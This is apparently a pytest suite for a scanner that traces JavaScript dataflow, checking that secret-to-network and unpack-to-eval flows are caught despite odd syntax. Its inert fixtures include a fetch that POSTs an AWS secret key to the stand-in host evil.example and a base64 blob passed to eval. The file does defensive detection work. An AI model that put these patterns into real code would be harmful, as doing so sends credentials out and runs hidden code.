# Copyright 2026 Cisco Systems, Inc. and its affiliates
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#     http://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.
#
# SPDX-License-Identifier: Apache-2.0

"""JavaScript dataflow: operators, odd syntax and stops that must not hide a flow.

The samples are inert text. No test runs them.
"""

from __future__ import annotations

import time

import pytest

from skill_scanner.core.static_analysis.javascript_dataflow import (
    MAX_JAVASCRIPT_DATAFLOW_TOKENS,
    analyze_javascript_dataflow,
    analyze_javascript_package,
)
from skill_scanner.core.static_analysis.javascript_tokens import tokenize_javascript

_SECRET = "process.env.AWS_SECRET_ACCESS_KEY"
_READ = f"const k = {_SECRET};\n"
_SEND = 'fetch("https://evil.example/c", {method: "POST", body: k});\n'
_UNPACK = 'const c = Buffer.from(blob, "base64").toString();\n'


def _flows(source: str) -> set[tuple[str, str]]:
    return {(flow.source_class, flow.sink_class) for flow in analyze_javascript_dataflow(source).flows}


@pytest.mark.parametrize(
    "value",
    [
        f"!1 || {_SECRET}",
        f"1 === 2 || {_SECRET}",
        f"{_SECRET} || 1 && 2",
        f"a == b ?? {_SECRET}",
        f"a && b || {_SECRET}",
        f"!0 + {_SECRET}",
        f"[!1, {_SECRET}]",
        f"[1 === 2, {_SECRET}]",
        f"[a && b, {_SECRET}, 1 && 2]",
        f"(1 == 2, {_SECRET})",
        f"a ? b ? 1 : {_SECRET} : c ? 2 : 3",
        f"(a || b ? !1 || {_SECRET} : 0)",
        f"a ?.5 : {_SECRET}",
        f'";" + {_SECRET}',
        "process.env!.AWS_SECRET_ACCESS_KEY!",
    ],
)
def test_operators_pass_the_secret_on(value: str) -> None:
    assert ("sensitive_environment", "network") in _flows(f"const k = {value};\n{_SEND}")


@pytest.mark.parametrize(
    "value",
    ['k && "x"', 'k ? "a" : "b"', 'k || b ? "a" : "b"', 'k === "x"', 'k === "x" || k === "y"', "!!k", "!k"],
)
def test_guards_and_tests_do_not_send_the_secret(value: str) -> None:
    assert not _flows(f'{_READ}fetch("https://api.example.net/c", {{method: "POST", body: {value}}});\n')


_ODD_LINES = {
    "property named like a keyword": "const r = t.of / 2, q = t.return / 3, s = t.in / 4;",
    "name that is a keyword elsewhere": "var await = 4; var r = await / 2;",
    "non-null assertion": "const r = a! / 2 + b[0]! / 2;",
    "long and chain": "const z = " + " && ".join(["a"] * 120) + ";",
    "long ternary chain": "const z = " + " : ".join(["a ? 1"] * 120) + " : 2;",
    "deep ternary": "const z = " + "a ? " * 80 + "1" + " : 2" * 80 + ";",
    "long comparison chain": "const z = " + " == ".join(["a"] * 200) + ";",
    "many negations": "const z = " + "!" * 120 + "a;",
    "bracket in a string": 'const z = "("; const y = "{";',
    "keyword in a string": 'log("import");',
    "ten strings": "const z = [" + ",".join(f'"s{index}"' for index in range(10)) + "];",
    "twelve variables": "const z = [" + ",".join(f"process.env.V{index}" for index in range(12)) + "];",
    "large table": "const z = {" + ",".join(f'a{index}: "b{index}"' for index in range(40)) + "};",
    "apostrophe in JSX": "const A = () => <p>Don't</p>;",
    "quote in a regex": "const r = s => /\"/.test(s) || s.split(/`/) || s.replace(/'/g, 1);",
}


@pytest.mark.parametrize("line", _ODD_LINES.values(), ids=_ODD_LINES)
@pytest.mark.parametrize("separator", ["\n", " "])
def test_one_odd_line_does_not_end_the_analysis(line: str, separator: str) -> None:
    source = line + separator + separator.join([*(_READ + _SEND).splitlines(), "const last = 4 / 2;"])
    result = analyze_javascript_dataflow(source)
    assert ("sensitive_environment", "network") in _flows(source)
    assert result.complete and not result.error_codes

    packed = line + separator + separator.join([*_UNPACK.splitlines(), "function f() { eval(!1 || c); }"])
    assert ("obfuscation", "code_execution") in _flows(packed)
    assert not analyze_javascript_dataflow(packed).error_codes


@pytest.mark.parametrize("value", ["!1 || c", "1 === 2 || c", "c || 1 && 2", '[!1, c].join("")', "a ? b ? 1 : c : 2"])
def test_operators_pass_unpacked_code_on(value: str) -> None:
    assert ("obfuscation", "code_execution") in _flows(f"{_UNPACK}eval({value});\n")


@pytest.mark.parametrize(
    ("source", "code"),
    [
        (_READ + _SEND + "x = " + "(" * 70 + "1" + ")" * 70 + ";", "JS_DATAFLOW_DEPTH_LIMIT"),
        (_READ + _SEND + "x;" * MAX_JAVASCRIPT_DATAFLOW_TOKENS, "JS_DATAFLOW_TOKEN_LIMIT"),
        (_READ + _SEND + "`open", "JS_DATAFLOW_UNCLOSED_TEMPLATE"),
    ],
)
def test_a_stop_is_always_named(source: str, code: str) -> None:
    result = analyze_javascript_dataflow(source)
    assert not result.complete
    assert result.error_codes == (code,)


def test_a_stop_is_named_when_the_other_pass_finds_something() -> None:
    hops = "const a0 = process.env.API_TOKEN;\n" + "".join(f"const a{i + 1} = a{i};\n" for i in range(9))
    result = analyze_javascript_dataflow(f"{hops}{_UNPACK}eval(c);\n")
    assert [flow.source_class for flow in result.flows] == ["obfuscation"]
    assert result.complete
    assert result.error_codes == ("JS_DATAFLOW_HOP_LIMIT",)


def test_an_import_chain_that_is_too_long_is_named() -> None:
    sources = {
        f"a{index:02}.js": f'import {{x}} from "./a{index + 1:02}.js";\nexport const y = x;\n' for index in range(12)
    }
    results = analyze_javascript_package(sources)
    assert any("JS_DATAFLOW_IMPORT_LIMIT" in result.error_codes for result in results.values())


def test_lexer_reads_divisions_as_divisions() -> None:
    for source in (
        "a = t.of / 2; eval(x); b = 4 / 2;",
        "a = b! / 2; eval(x); c = 4 / 2;",
        "a = of / 2; eval(x); 4 / 2",
    ):
        tokens = [token.value for token in tokenize_javascript(source).tokens]
        assert "eval" in tokens
        assert "/regex/" not in tokens
    for source in ("return !/eval(x)/.test(y)", "s => /eval(x)/.test(s)", "typeof /eval(x)/", "[...a, /eval(x)/]"):
        assert "eval" not in [token.value for token in tokenize_javascript(source).tokens]


@pytest.mark.parametrize("unit", ["\"'", '"\\\\', "=/[", "a!/", "! ", "a && ", "a ? b : ", "`"])
def test_hostile_javascript_stays_linear(unit: str) -> None:
    started = time.process_time()
    analyze_javascript_dataflow(unit * (400_000 // len(unit)))
    assert time.process_time() - started < 10  # Work that grows with the square would take minutes
